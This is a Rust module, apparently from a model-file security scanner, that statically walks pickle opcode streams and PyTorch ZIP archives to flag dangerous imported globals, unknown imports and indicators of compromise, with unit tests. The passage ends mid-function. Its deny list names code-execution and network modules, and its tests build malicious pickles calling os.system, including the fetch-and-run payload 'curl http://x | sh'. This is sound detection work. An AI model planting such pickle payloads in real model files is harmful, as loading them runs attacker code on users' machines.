//! Pickle-based weights, never unpickled: a bounded opcode walker (protocols 0
//! to 5) names every global a stream imports and whether it is called. Each
//! import is classified as it is seen; only a few examples are kept.

use std::collections::{HashMap, HashSet};
use std::io::{self, BufReader, Read};
use std::path::Path;
use std::sync::OnceLock;

use super::bounded::{open_regular, read_at};
use super::files::{python_findings, MAX_TEXT};
use super::ioc::{self, IocScanner};
use super::payload::{display_name, is_code_member};
use super::report::{Finding, Severity, Tally};

/// Most pickle bytes read from one stream.
const MAX_PICKLE_BYTES: u64 = 64 << 20;
const MAX_STACK: usize = 1_000_000;
const MAX_MEMO: usize = 1_000_000;
const MAX_LINE: usize = 4096;
const KEEP_STR: usize = 160;
const MAX_STRING_READ: u64 = 1 << 20;
/// Distinct dangerous and unknown imports kept as examples.
const MAX_DANGEROUS: usize = 16;
const MAX_UNKNOWN: usize = 64;
const MAX_PICKLES: usize = 8;
const LEGACY_TORCH_PICKLES: usize = 5;
/// What a pickle ZIP is held to: entries examined, bytes inflated in all members.
struct ZipLimits {
    entries: usize,
    bytes: u64,
}

const ZIP_LIMITS: ZipLimits = ZipLimits {
    entries: 100_000,
    bytes: 256 << 20,
};

#[derive(Debug, Clone)]
pub struct Global {
    pub module: String,
    pub name: String,
    pub via: &'static str,
    /// Offset in the pickle stream of the first import opcode.
    pub offset: u64,
    pub called: bool,
    pub args: Vec<String>,
}

#[derive(Debug)]
pub enum Stop {
    Malformed(String),
    Limit(String),
}

type Res<T> = Result<T, Stop>;

fn malformed<T>(msg: &str) -> Res<T> {
    Err(Stop::Malformed(msg.to_string()))
}

fn limit<T>(msg: String) -> Res<T> {
    Err(Stop::Limit(msg))
}

#[derive(Debug, Default)]
pub struct Walk {
    /// Distinct dangerous imports, at most [`MAX_DANGEROUS`].
    pub dangerous: Vec<Global>,
    /// Distinct `module.name` imports outside the allow-list, at most
    /// [`MAX_UNKNOWN`], and where the first sits.
    pub unknown: Vec<String>,
    pub first_unknown: Option<u64>,
    pub pickles: usize,
    pub bytes: u64,
    /// The stream (counting from 1) that stopped the walk, and why.
    pub stop: Option<(usize, Stop)>,
    pub iocs: Vec<ioc::IocHit>,
}

impl Walk {
    /// Classifies an import at once. A dangerous one is kept (once per name)
    /// so its call can be recorded; the slot is `None` past the cap.
    fn import(
        &mut self,
        module: String,
        name: String,
        via: &'static str,
        offset: u64,
    ) -> Option<usize> {
        match classify(&module, &name) {
            Verdict::Safe => None,
            Verdict::Unknown => {
                let label = format!("{module}.{name}");
                if self.unknown.len() < MAX_UNKNOWN && !self.unknown.contains(&label) {
                    self.unknown.push(label);
                    self.first_unknown.get_or_insert(offset);
                }
                None
            }
            Verdict::Dangerous => {
                let found =
                    (self.dangerous.iter()).position(|g| g.module == module && g.name == name);
                found.or_else(|| {
                    (self.dangerous.len() < MAX_DANGEROUS).then(|| {
                        let (called, args) = (false, Vec::new());
                        let g = Global {
                            module,
                            name,
                            via,
                            offset,
                            called,
                            args,
                        };
                        self.dangerous.push(g);
                        self.dangerous.len() - 1
                    })
                })
            }
        }
    }
}

#[derive(Clone, Debug)]
enum Item {
    Str(String),
    Mark,
    /// An import; the slot is its entry in [`Walk::dangerous`], if it has one.
    Global(Option<usize>),
    Tuple(Vec<String>),
    Other,
}

struct Cur<R> {
    r: R,
    buf: Vec<u8>,
    at: usize,
    filled: usize,
    pos: u64,
    iocs: IocScanner,
}

impl<R: Read> Cur<R> {
    fn new(r: R) -> Self {
        Cur {
            r,
            buf: vec![0; 64 * 1024],
            at: 0,
            filled: 0,
            pos: 0,
            iocs: IocScanner::new(0),
        }
    }

    fn fill(&mut self) -> Res<bool> {
        if self.at < self.filled {
            return Ok(true);
        }
        if self.pos >= MAX_PICKLE_BYTES {
            return limit(format!(
                "is longer than the {MAX_PICKLE_BYTES} byte scan limit"
            ));
        }
        loop {
            match self.r.read(&mut self.buf) {
                Ok(0) => return Ok(false),
                Ok(n) => {
                    self.iocs.feed(&self.buf[..n]);
                    (self.at, self.filled) = (0, n);
                    return Ok(true);
                }
                Err(e) if e.kind() == io::ErrorKind::Interrupted => {}
                Err(e) => return limit(format!("could not be read to its end: {e}")),
            }
        }
    }

    fn byte(&mut self) -> Res<u8> {
        if !self.fill()? {
            return malformed("ends inside an opcode");
        }
        self.at += 1;
        self.pos += 1;
        Ok(self.buf[self.at - 1])
    }

    fn peek(&mut self) -> Res<Option<u8>> {
        Ok(self.fill()?.then(|| self.buf[self.at]))
    }

    fn take(&mut self, n: u64, keep: bool) -> Res<Vec<u8>> {
        if self.pos.saturating_add(n) > MAX_PICKLE_BYTES + 1 {
            return limit(format!(
                "has an operand of {n} bytes that runs past the scan limit"
            ));
        }
        let (mut out, mut left) = (Vec::new(), n);
        while left > 0 {
            if !self.fill()? {
                return malformed("ends inside an operand");
            }
            let k = ((self.filled - self.at) as u64).min(left) as usize;
            if keep {
                out.extend_from_slice(&self.buf[self.at..self.at + k]);
            }
            self.at += k;
            self.pos += k as u64;
            left -= k as u64;
        }
        Ok(out)
    }

    fn uint(&mut self, n: usize) -> Res<u64> {
        let mut full = [0u8; 8];
        full[..n].copy_from_slice(&self.take(n as u64, true)?);
        Ok(u64::from_le_bytes(full))
    }

    fn line(&mut self) -> Res<Vec<u8>> {
        let mut out = Vec::new();
        loop {
            match self.byte()? {
                b'\n' => return Ok(out),
                _ if out.len() >= MAX_LINE => return malformed("has a text operand with no end"),
                b => out.push(b),
            }
        }
    }

    fn index(&mut self) -> Res<u64> {
        Ok(String::from_utf8_lossy(&self.line()?)
            .trim()
            .parse()
            .unwrap_or(u64::MAX))
    }
}

fn short(bytes: &[u8]) -> String {
    String::from_utf8_lossy(bytes)
        .chars()
        .take(KEEP_STR)
        .collect()
}

struct Walker<'a> {
    stack: Vec<Item>,
    memo: HashMap<u64, Item>,
    walk: &'a mut Walk,
}

impl Walker<'_> {
    fn push(&mut self, i: Item) -> Res<()> {
        if self.stack.len() >= MAX_STACK {
            return limit("grows its value stack past 1,000,000 items".into());
        }
        self.stack.push(i);
        Ok(())
    }

    fn pop(&mut self) -> Item {
        self.stack.pop().unwrap_or(Item::Other)
    }
    /// Pops down to and including the last mark; the items above it, in order.
    fn pop_mark(&mut self) -> Vec<Item> {
        match self.stack.iter().rposition(|i| matches!(i, Item::Mark)) {
            Some(p) => {
                let mut items = self.stack.split_off(p);
                items.remove(0);
                items
            }
            None => std::mem::take(&mut self.stack),
        }
    }

    fn global(&mut self, module: String, name: String, via: &'static str, offset: u64) -> Item {
        Item::Global(self.walk.import(module, name, via, offset))
    }

    fn call(&mut self, callable: &Item, args: &Item) {
        if let Item::Global(Some(i)) = callable {
            let g = &mut self.walk.dangerous[*i];
            g.called = true;
            if let Item::Tuple(a) = args {
                g.args = a.clone();
            }
        }
    }

    fn strings(items: &[Item]) -> Vec<String> {
        let strs = items.iter().filter_map(|i| {
            if let Item::Str(s) = i {
                Some(s.clone())
            } else {
                None
            }
        });
        strs.take(6).collect()
    }

    fn memo_put(&mut self, idx: u64) -> Res<()> {
        if self.memo.len() >= MAX_MEMO && !self.memo.contains_key(&idx) {
            return limit("grows its memo past 1,000,000 entries".into());
        }
        let top = self.stack.last().cloned().unwrap_or(Item::Other);
        self.memo.insert(idx, top);
        Ok(())
    }

    fn memo_get(&mut self, idx: u64) -> Res<()> {
        let v = self.memo.get(&idx).cloned().unwrap_or(Item::Other);
        self.push(v)
    }
    fn skip_push<R: Read>(&mut self, c: &mut Cur<R>, n: u64) -> Res<()> {
        c.take(n, false)?;
        self.push(Item::Other)
    }

    fn run<R: Read>(&mut self, c: &mut Cur<R>) -> Res<()> {
        loop {
            let op_at = c.pos;
            let op = c.byte()?;
            match op {
                b'.' => return Ok(()),
                b'(' => self.push(Item::Mark)?,
                b'0' | b'a' | b'b' => {
                    self.pop();
                }
                b'1' | b'e' | b'u' | 0x90 => {
                    self.pop_mark();
                }
                b'2' => {
                    let top = self.stack.last().cloned().unwrap_or(Item::Other);
                    self.push(top)?;
                }
                b'F' | b'I' | b'L' | b'P' => {
                    c.line()?;
                    self.push(Item::Other)?;
                }
                b'K' | 0x82 => self.skip_push(c, 1)?,
                b'M' | 0x83 => self.skip_push(c, 2)?,
                b'J' | 0x84 => self.skip_push(c, 4)?,
                b'G' => self.skip_push(c, 8)?,
                b'N' | 0x88 | 0x89 | b'}' | b']' | 0x8f | 0x97 => self.push(Item::Other)?,
                b'Q' => {
                    self.pop();
                    self.push(Item::Other)?;
                }
                b'S' | b'V' => {
                    let s = short(&c.line()?);
                    let quotes: &[char] = if op == b'S' { &['\'', '"'] } else { &[] };
                    self.push(Item::Str(s.trim_matches(quotes).to_string()))?;
                }
                // Length-prefixed strings and bytes; only strings are kept.
                b'T' | b'X' | b'B' | b'U' | b'C' | 0x8c | 0x8d | 0x8e | 0x96 => {
                    let n = c.uint(match op {
                        b'T' | b'X' | b'B' => 4,
                        b'U' | b'C' | 0x8c => 1,
                        _ => 8,
                    })?;
                    let item =
                        if matches!(op, b'T' | b'X' | b'U' | 0x8c | 0x8d) && n <= MAX_STRING_READ {
                            Item::Str(short(&c.take(n, true)?))
                        } else {
                            c.take(n, false)?;
                            Item::Other
                        };
                    self.push(item)?;
                }
                b'c' | b'i' => {
                    let module = short(&c.line()?);
                    let name = short(&c.line()?);
                    if op == b'c' {
                        let g = self.global(module, name, "GLOBAL", op_at);
                        self.push(g)?;
                    } else {
                        let args = Self::strings(&self.pop_mark());
                        if let Item::Global(Some(i)) = self.global(module, name, "INST", op_at) {
                            let g = &mut self.walk.dangerous[i];
                            (g.called, g.args) = (true, args);
                        }
                        self.push(Item::Other)?;
                    }
                }
                0x93 => {
                    let (name, module) = (self.pop(), self.pop());
                    let (m, n) = match (module, name) {
                        (Item::Str(m), Item::Str(n)) => (m, n),
                        _ => ("<unresolved>".to_string(), "<unresolved>".to_string()),
                    };
                    let g = self.global(m, n, "STACK_GLOBAL", op_at);
                    self.push(g)?;
                }
                b'd' | b'l' | 0x91 => {
                    self.pop_mark();
                    self.push(Item::Other)?;
                }
                b'o' => {
                    let items = self.pop_mark();
                    if let Some(first) = items.first() {
                        self.call(&first.clone(), &Item::Tuple(Self::strings(&items[1..])));
                    }
                    self.push(Item::Other)?;
                }
                b'g' | b'h' | b'j' | b'p' | b'q' | b'r' => {
                    let i = match op {
                        b'g' | b'p' => c.index()?,
                        b'h' | b'q' => c.uint(1)?,
                        _ => c.uint(4)?,
                    };
                    if matches!(op, b'g' | b'h' | b'j') {
                        self.memo_get(i)?;
                    } else {
                        self.memo_put(i)?;
                    }
                }
                // MEMOIZE stores at the next free slot, whatever BINPUT filled.
                0x94 => self.memo_put(self.memo.len() as u64)?,
                b's' => {
                    self.pop();
                    self.pop();
                }
                b't' => {
                    let items = self.pop_mark();
                    self.push(Item::Tuple(Self::strings(&items)))?;
                }
                b')' => self.push(Item::Tuple(Vec::new()))?,
                0x80 => {
                    c.take(1, false)?;
                }
                b'R' | 0x81 | 0x92 => {
                    if op == 0x92 {
                        self.pop();
                    }
                    let (args, callable) = (self.pop(), self.pop());
                    self.call(&callable, &args);
                    self.push(Item::Other)?;
                }
                0x85..=0x87 => {
                    let mut strings = Vec::new();
                    for _ in 0..op - 0x84 {
                        if let Item::Str(s) = self.pop() {
                            strings.push(s);
                        }
                    }
                    strings.reverse();
                    self.push(Item::Tuple(strings))?;
                }
                0x8a | 0x8b => {
                    let n = c.uint(if op == 0x8a { 1 } else { 4 })?;
                    self.skip_push(c, n)?;
                }
                0x95 => {
                    c.take(8, false)?;
                }
                0x98 => {}
                other => {
                    return malformed(&format!(
                        "has an unknown opcode 0x{other:02x} at byte {op_at}"
                    ))
                }
            }
        }
    }
}

pub fn walk<R: Read>(reader: R) -> Walk {
    let mut c = Cur::new(reader);
    let mut out = Walk::default();
    // b"\x80\x02\x8a\x0a" + torch's magic number.
    let legacy_torch = c.fill().is_ok()
        && c.buf[c.at..c.filled]
            .starts_with(b"\x80\x02\x8a\x0a\x6c\xfc\x9c\x46\xf9\x20\x6a\xa8\x50\x19");
    let streams = if legacy_torch {
        LEGACY_TORCH_PICKLES
    } else {
        MAX_PICKLES
    };
    for index in 1..=streams {
        let mut w = Walker {
            stack: Vec::new(),
            memo: HashMap::new(),
            walk: &mut out,
        };
        if let Err(stop) = w.run(&mut c) {
            out.stop = Some((index, stop));
            break;
        }
        out.pickles += 1;
        if !matches!(c.peek(), Ok(Some(_))) {
            break;
        }
        if index == streams && !legacy_torch {
            out.stop = Some((
                index + 1,
                Stop::Limit(format!("has more than {streams} pickle streams")),
            ));
        }
    }
    out.bytes = c.pos;
    out.iocs = std::mem::take(&mut c.iocs.hits);
    out
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Verdict {
    Safe,
    Unknown,
    Dangerous,
}

/// Whether `name` is one of the space-separated `list`.
macro_rules! listed {
    ($list:expr, $name:expr) => {{
        static SET: OnceLock<HashSet<&'static str>> = OnceLock::new();
        SET.get_or_init(|| $list.split(' ').collect())
            .contains($name)
    }};
}

/// Modules whose import in a model file means code execution or I/O.
const DANGEROUS_MODULES: &str = "os posix nt subprocess sys socket shutil pty importlib runpy webbrowser ctypes requests urllib urllib2 base64 marshal pickle _pickle cPickle commands popen2 multiprocessing http httplib ftplib telnetlib smtplib code codeop pdb timeit zipimport pip setuptools distutils platform tempfile glob pathlib";
const DANGEROUS_BUILTINS: &str = "eval exec compile open __import__ getattr setattr delattr globals locals vars input breakpoint execfile reload memoryview";
const SAFE_BUILTINS: &str =
    "set frozenset list dict tuple bytearray bytes int float complex bool str slice range object";
const TORCH_UTILS: &str = "_rebuild_tensor _rebuild_tensor_v2 _rebuild_tensor_v3 _rebuild_parameter _rebuild_parameter_with_state _rebuild_qtensor _rebuild_meta_tensor_no_storage _rebuild_device_tensor_from_numpy";
const TORCH_DTYPES: &str = "float16 float32 float64 bfloat16 half float double int8 int16 int32 int64 uint8 bool complex64 complex128 Size device dtype per_tensor_affine per_channel_affine per_tensor_symmetric per_channel_symmetric per_channel_affine_float_qparams qint8 quint8 qint32 quint4x2 quint2x4";
/// `torch.jit._pickle`'s helpers, which TorchScript archives call.
const TORCH_JIT_PICKLE: &str = "build_intlist build_tensorlist build_doublelist build_boollist build_tensor_from_id restore_type_tag";
const NUMPY_SCALARS: &str = "float16 float32 float64 int8 int16 int32 int64 uint8 uint16 uint32 uint64 bool_ complex64 complex128 intc longlong ulonglong";

pub fn classify(module: &str, name: &str) -> Verdict {
    let module = match module {
        "__builtin__" => "builtins",
        "copy_reg" => "copyreg",
        m => m,
    };
    if module == "builtins" {
        return if listed!(DANGEROUS_BUILTINS, name) {
            Verdict::Dangerous
        } else if listed!(SAFE_BUILTINS, name) {
            Verdict::Safe
        } else {
            Verdict::Unknown
        };
    }
    if listed!(
        DANGEROUS_MODULES,
        module.split('.').next().unwrap_or(module)
    ) {
        return Verdict::Dangerous;
    }
    let safe = match module {
        "torch._utils" => listed!(TORCH_UTILS, name),
        "torch" => name.ends_with("Storage") || listed!(TORCH_DTYPES, name),
        "torch.jit._pickle" => listed!(TORCH_JIT_PICKLE, name),
        // TorchScript classes: resolved by torch's own unpickler, not imported.
        m if m == "__torch__" || m.starts_with("__torch__.") => true,
        "torch.storage" => matches!(name, "UntypedStorage" | "TypedStorage"),
        "torch.nn.parameter" => matches!(name, "Parameter" | "Buffer"),
        "collections" => matches!(name, "OrderedDict" | "defaultdict" | "Counter" | "deque"),
        "copyreg" => name == "_reconstructor",
        "_codecs" => name == "encode",
        "numpy" => matches!(name, "ndarray" | "dtype") || listed!(NUMPY_SCALARS, name),
        "numpy.core.multiarray" | "numpy._core.multiarray" => {
            matches!(name, "_reconstruct" | "scalar")
        }
        "numpy.core.numeric" | "numpy._core.numeric" => name == "_frombuffer",
        "numpy.dtypes" => name.ends_with("DType"),
        _ => false,
    };
    if safe {
        Verdict::Safe
    } else {
        Verdict::Unknown
    }
}

/// Findings for one walked stream; `located` says its offsets are the file's.
fn report(walk: &Walk, what: &str, located: bool, out: &mut Vec<Finding>) {
    match &walk.stop {
        Some((n, Stop::Malformed(why))) => out.push(Finding::new(
            "LLMMAN-PICKLE-MALFORMED",
            Severity::Medium,
            "Pickle stream cannot be followed to its end",
            format!("{what} (stream {n}) stops making sense: it {why}. Globals seen before that point were still checked."),
        )),
        Some((n, Stop::Limit(why))) => out.push(Finding::partial(
            Severity::High,
            "Pickle not fully inspected",
            format!("{what} (stream {n}) {why}. Globals seen before that point were checked; the rest was not."),
        )),
        None => {}
    }
    let place = |f: Finding, offset: u64| if located { f.at_offset(offset) } else { f };
    for g in &walk.dangerous {
        let called = if g.called {
            " and the stream calls it"
        } else {
            ""
        };
        let args = if g.args.is_empty() {
            String::new()
        } else {
            format!(" with {:?}", g.args)
        };
        let f = Finding::new(
            "LLMMAN-PICKLE-DANGEROUS-GLOBAL",
            Severity::Critical,
            format!("Pickle imports {}.{}", g.module, g.name),
            format!("{what} imports {}.{} via {}{called}{args}. Loading it with pickle.load or torch.load runs this code.", g.module, g.name, g.via),
        )
        .with_evidence(format!("{}.{}{}", g.module, g.name, args).as_bytes());
        out.push(place(f, g.offset));
    }
    if let Some(first) = walk.unknown.first() {
        let more = if walk.unknown.len() > 12 { ", ..." } else { "" };
        let f = Finding::new(
            "LLMMAN-PICKLE-UNKNOWN-GLOBAL",
            Severity::High,
            "Pickle imports code outside the tensor allow-list",
            format!(
                "{what} imports {} global(s) that are not torch, numpy or collections tensor internals: {}{more}. Unpickling imports and may call each of them.",
                walk.unknown.len(),
                walk.unknown[..walk.unknown.len().min(12)].join(", ")
            ),
        )
        .with_evidence(first.as_bytes());
        out.push(place(f, walk.first_unknown.unwrap_or(0)));
    }
    out.extend(ioc::finding_for(&walk.iocs, what).map(|f| if located { f } else { f.unlocated() }));
}

pub const PICKLE_EXTENSIONS: &[&str] = &["bin", "pt", "pth", "pkl", "pickle", "ckpt", "joblib"];

pub fn has_pickle_extension(path: &Path) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| PICKLE_EXTENSIONS.contains(&e.to_ascii_lowercase().as_str()))
}

fn zip_archive(path: &Path) -> zip::result::ZipResult<zip::ZipArchive<BufReader<std::fs::File>>> {
    zip::ZipArchive::new(BufReader::new(open_regular(path)?))
}

pub fn zip_has_pickle(path: &Path) -> bool {
    zip_archive(path).is_ok_and(|a| {
        let n = a.len().min(ZIP_LIMITS.entries);
        (0..n).any(|i| {
            a.name_for_index(i)
                .is_some_and(|r| r.is_ok_and(|n| n.ends_with(".pkl")))
        })
    })
}

/// Scans a pickle-format file; `by_extension` makes its mere presence a finding.
pub fn scan(path: &Path, by_extension: bool) -> io::Result<Vec<Finding>> {
    let mut file = open_regular(path)?;
    let head = read_at(&mut file, 0, 4)?;
    let mut out = Vec::new();
    let archive = head.starts_with(b"PK\x03\x04").then(|| zip_archive(path));
    if by_extension && !matches!(archive, Some(Ok(_))) {
        out.push(format_finding(path, PICKLE));
    }
    match archive {
        Some(Ok(archive)) => scan_zip(path, archive, by_extension, &ZIP_LIMITS, &mut out),
        Some(Err(e)) => out.push(Finding::new(
            "LLMMAN-PICKLE-MALFORMED",
            Severity::Medium,
            "Archive cannot be opened",
            format!("The file starts like a ZIP but its central directory is unreadable: {e}."),
        )),
        None => {
            let w = walk(BufReader::new(open_regular(path)?));
            let limited = matches!(w.stop, Some((_, Stop::Limit(_))));
            if head.first() == Some(&0x80) || w.pickles > 0 || limited {
                report(&w, "The pickle stream", true, &mut out);
            }
        }
    }
    Ok(out)
}

/// A pickle ZIP: every `.pkl` member is walked, every Python member reported and
/// scanned, within `lim` for the whole archive.
fn scan_zip(
    path: &Path,
    mut archive: zip::ZipArchive<BufReader<std::fs::File>>,
    by_extension: bool,
    lim: &ZipLimits,
    out: &mut Vec<Finding>,
) {
    let entries = archive.len();
    let (mut torch, mut todo) = (false, Vec::new());
    let (mut native, mut python) = (Tally::default(), Tally::default());
    for i in 0..entries.min(lim.entries) {
        let Some(Ok(name)) = archive.name_for_index(i) else {
            continue;
        };
        let lower = name.to_ascii_lowercase();
        if name.ends_with(".pkl") {
            torch |= name.ends_with("data.pkl");
            todo.push((i, true, display_name(&name)));
        } else if lower.ends_with(".py") || lower.ends_with(".pyc") {
            // TorchScript sources are compiled by torch, not imported; still scanned.
            if !name.contains("code/__torch__") {
                python.add(|| display_name(&name));
            }
            todo.push((i, false, display_name(&name)));
        } else if is_code_member(&name) {
            native.add(|| display_name(&name));
        }
    }
    if torch || by_extension {
        out.push(format_finding(path, if torch { TORCH } else { ZIP }));
    }
    if entries > lim.entries {
        out.push(Finding::partial(
            Severity::High,
            "Archive not fully inspected",
            format!(
                "The archive has {entries} entries; only the first {} were examined.",
                lim.entries
            ),
        ));
    }
    #[rustfmt::skip]
    let rows = [
        (&native, Severity::Critical, "Executable inside a model archive", "native or script members"),
        (&python, Severity::High, "Python code inside a model archive", "Python members, which importing the package executes"),
    ];
    for (tally, severity, title, kind) in rows {
        if !tally.is_empty() {
            out.push(Finding::new(
                "LLMMAN-EXECUTABLE-IN-MODEL",
                severity,
                title,
                format!("The archive holds {kind}: {}.", tally.examples()),
            ));
        }
    }

    let (mut used, mut skipped) = (0u64, Tally::default());
    for (i, is_pickle, name) in todo {
        let left = lim.bytes.saturating_sub(used).min(MAX_PICKLE_BYTES);
        if left == 0 {
            skipped.add(|| name);
            continue;
        }
        let entry = match archive.by_index(i) {
            Ok(e) => e,
            Err(e) => {
                out.push(Finding::new(
                    "LLMMAN-PICKLE-MALFORMED",
                    Severity::Medium,
                    "Archive member cannot be read",
                    format!("{name}: {e}"),
                ));
                continue;
            }
        };
        if entry.size() > left {
            out.push(Finding::partial(
                Severity::High,
                "Archive member only partly inspected",
                format!(
                    "{name} inflates to {} bytes; only the first {left} were inspected.",
                    entry.size()
                ),
            ));
        }
        let mut found = Vec::new();
        if is_pickle {
            let w = walk(entry.take(left));
            used += w.bytes;
            report(&w, &format!("Pickle member {name}"), false, &mut found);
        } else {
            let mut buf = Vec::new();
            match entry.take(left.min(MAX_TEXT)).read_to_end(&mut buf) {
                Ok(n) => used += n as u64,
                Err(e) => found.push(Finding::read_error(&e)),
            }
            found.extend(python_findings(&String::from_utf8_lossy(&buf)));
        }
        for f in found {
            let mut f = f.unlocated();
            f.detail = format!("In {name}: {}", f.detail);
            out.push(f);
        }
    }
    if !skipped.is_empty() {
        out.push(Finding::partial(
            Severity::High,
            "Archive members not inspected",
            format!("The members' inflated size passed the {} byte budget for one archive; not inspected: {}.", lim.bytes, skipped.examples()),
        ));
    }
}

const TORCH: &str = "a PyTorch archive (a ZIP holding data.pkl)";
const ZIP: &str = "a ZIP archive";
const PICKLE: &str = "a pickle-format file";

fn format_finding(path: &Path, kind: &str) -> Finding {
    Finding::new(
        "LLMMAN-PICKLE-FORMAT",
        Severity::Medium,
        "Pickle-based weights",
        format!(
            "{} is {kind}. Pickle can execute arbitrary code when loaded; safetensors or GGUF cannot. The opcode stream was inspected without executing it.",
            path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default()
        ),
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::scan::testutil::*;

    fn globals_of(p: &[u8]) -> Vec<(String, String, bool)> {
        walk(p)
            .dangerous
            .into_iter()
            .map(|g| (g.module, g.name, g.called))
            .collect()
    }

    #[test]
    fn walker_names_the_global_and_the_call() {
        let g = globals_of(&reduce_pickle("os", "system", "echo hi"));
        assert_eq!(g, [("os".to_string(), "system".to_string(), true)]);
        let w = walk(&reduce_pickle("posix", "system", "id")[..]);
        assert_eq!(w.dangerous[0].args, ["id"]);
        assert_eq!(w.pickles, 1);
        assert!(w.stop.is_none());
    }

    #[test]
    fn stack_global_with_memoized_strings_is_resolved() {
        let g = globals_of(&stack_global_pickle("subprocess", "Popen", "id"));
        assert_eq!(g, [("subprocess".to_string(), "Popen".to_string(), true)]);
    }

    #[test]
    fn protocol_zero_inst_and_obj_are_followed() {
        let inst = b"(S'id'\nios\nsystem\n.";
        let w = walk(&inst[..]);
        assert_eq!(w.dangerous[0].module, "os");
        assert!(w.dangerous[0].called);
        let obj = b"(cos\nsystem\nS'id'\no.";
        let w = walk(&obj[..]);
        assert!(w.dangerous[0].called, "{:?}", w.dangerous);
    }

    #[test]
    fn classification_follows_the_allow_and_deny_lists() {
        for (m, n) in [
            ("os", "system"),
            ("subprocess", "Popen"),
            ("builtins", "eval"),
            ("__builtin__", "exec"),
            ("posix", "system"),
            ("socket", "socket"),
            ("os.path", "join"),
            ("pickle", "loads"),
            ("importlib", "import_module"),
            ("ctypes", "CDLL"),
            ("urllib.request", "urlopen"),
            ("base64", "b64decode"),
            ("marshal", "loads"),
            ("shutil", "rmtree"),
            ("sys", "exit"),
            ("pty", "spawn"),
            ("runpy", "run_path"),
            ("webbrowser", "open"),
            ("requests", "get"),
            ("nt", "system"),
        ] {
            assert_eq!(classify(m, n), Verdict::Dangerous, "{m}.{n}");
        }
        for (m, n) in [
            ("torch._utils", "_rebuild_tensor_v2"),
            ("torch", "FloatStorage"),
            ("torch", "BFloat16Storage"),
            ("collections", "OrderedDict"),
            ("numpy.core.multiarray", "_reconstruct"),
            ("numpy", "dtype"),
            ("numpy", "ndarray"),
            ("torch", "per_tensor_affine"),
            ("torch", "qint8"),
            ("torch.jit._pickle", "build_intlist"),
            ("__torch__", "MyModule"),
            ("__torch__.torch.nn.modules.container", "Sequential"),
            ("_codecs", "encode"),
            ("builtins", "set"),
            ("torch.nn.parameter", "Parameter"),
        ] {
            assert_eq!(classify(m, n), Verdict::Safe, "{m}.{n}");
        }
        for (m, n) in [
            ("sklearn.tree", "DecisionTree"),
            ("torch", "load"),
            ("torch.storage", "_load_from_bytes"),
            ("transformers.x", "Y"),
            ("builtins", "type"),
        ] {
            assert_eq!(classify(m, n), Verdict::Unknown, "{m}.{n}");
        }
    }

    #[test]
    fn benign_torch_state_dict_has_no_dangerous_or_unknown_globals() {
        let w = walk(&torch_state_dict_pickle()[..]);
        assert!(w.stop.is_none(), "{:?}", w.stop);
        let mut out = Vec::new();
        report(&w, "test", true, &mut out);
        assert!(out.is_empty(), "{out:#?}");
        assert!(w.dangerous.is_empty() && w.unknown.is_empty());
    }

    fn scan_file(name: &str, bytes: &[u8]) -> Vec<Finding> {
        scan_bytes(name, bytes).findings
    }

    fn ids(f: &[Finding]) -> Vec<&str> {
        f.iter().map(|f| f.id.as_str()).collect()
    }

    #[test]
    fn os_system_reduce_is_critical_and_presence_is_medium() {
        let f = scan_file(
            "model.bin",
            &reduce_pickle("posix", "system", "curl http://x | sh"),
        );
        assert!(f
            .iter()
            .any(|f| f.id == "LLMMAN-PICKLE-FORMAT" && f.severity == Severity::Medium));
        let d = f
            .iter()
            .find(|f| f.id == "LLMMAN-PICKLE-DANGEROUS-GLOBAL")
            .expect("dangerous");
        assert_eq!(d.severity, Severity::Critical);
        assert!(d.evidence.as_ref().unwrap().contains("curl"));
        let f = scan_file("model.pkl", &stack_global_pickle("builtins", "eval", "1+1"));
        assert!(ids(&f).contains(&"LLMMAN-PICKLE-DANGEROUS-GLOBAL"));
    }

    #[test]
    fn unknown_global_is_high() {
        let f = scan_file("m.joblib", &reduce_pickle("sklearn.tree", "Tree", "x"));
        assert!(f
            .iter()
            .any(|f| f.id == "LLMMAN-PICKLE-UNKNOWN-GLOBAL" && f.severity == Severity::High));
    }

    #[test]
    fn torch_zip_archive_is_inspected_through_data_pkl() {
        let benign = zip_with("archive/data.pkl", &torch_state_dict_pickle());
        let f = scan_file("model.pt", &benign);
        assert_eq!(ids(&f), ["LLMMAN-PICKLE-FORMAT"], "{f:#?}");
        let evil = zip_with("archive/data.pkl", &reduce_pickle("os", "system", "id"));
        let f = scan_file("model.bin", &evil);
        assert!(ids(&f).contains(&"LLMMAN-PICKLE-DANGEROUS-GLOBAL"));
        // No extension, but a data.pkl member still marks it.
        let f = scan_file("weights", &evil);
        assert!(
            ids(&f).contains(&"LLMMAN-PICKLE-FORMAT")
                && ids(&f).contains(&"LLMMAN-PICKLE-DANGEROUS-GLOBAL")
        );
    }

    #[test]
    fn non_pickle_bin_is_only_a_presence_finding_and_truncated_pickle_is_malformed() {
        let f = scan_file(
            "tokens.bin",
            b"just some bytes that are not a pickle at all",
        );
        assert_eq!(ids(&f), ["LLMMAN-PICKLE-FORMAT"]);
        let mut p = reduce_pickle("os", "system", "id");
        p.truncate(p.len() - 4);
        let f = scan_file("m.pkl", &p);
        assert!(ids(&f).contains(&"LLMMAN-PICKLE-MALFORMED"));
        assert!(ids(&f).contains(&"LLMMAN-PICKLE-DANGEROUS-GLOBAL"));
    }

    #[test]
    fn ioc_inside_a_pickle_is_critical() {
        let f = scan_file(
            "m.pkl",
            &reduce_pickle("collections", "OrderedDict", "ollie_cam.bmp"),
        );
        assert!(f.iter().any(|f| f.id == "LLMMAN-IOC-OLLIE"));
    }

    #[test]
    fn hostile_streams_never_panic_or_run_away() {
        // Deeply nested marks, huge operands, endless lines.
        let marks = vec![b'('; 2_000_000];
        let w = walk(&marks[..]);
        assert!(w.stop.is_some());
        let mut big = vec![b'X'];
        big.extend_from_slice(&u32::MAX.to_le_bytes());
        let w = walk(&big[..]);
        assert!(w.stop.is_some());
        let mut line = vec![b'c'];
        line.extend(std::iter::repeat_n(b'a', 100_000));
        assert!(walk(&line[..]).stop.is_some());
        let mut seed = 5u64;
        for len in 0..300usize {
            let mut b = Vec::new();
            for _ in 0..len {
                seed ^= seed << 13;
                seed ^= seed >> 7;
                seed ^= seed << 17;
                b.push(seed as u8);
            }
            let _ = walk(&b[..]);
        }
    }

    fn exactly<'a>(f: &'a [Finding], id: &str) -> &'a Finding {
        let found: Vec<&Finding> = f.iter().filter(|f| f.id == id).collect();
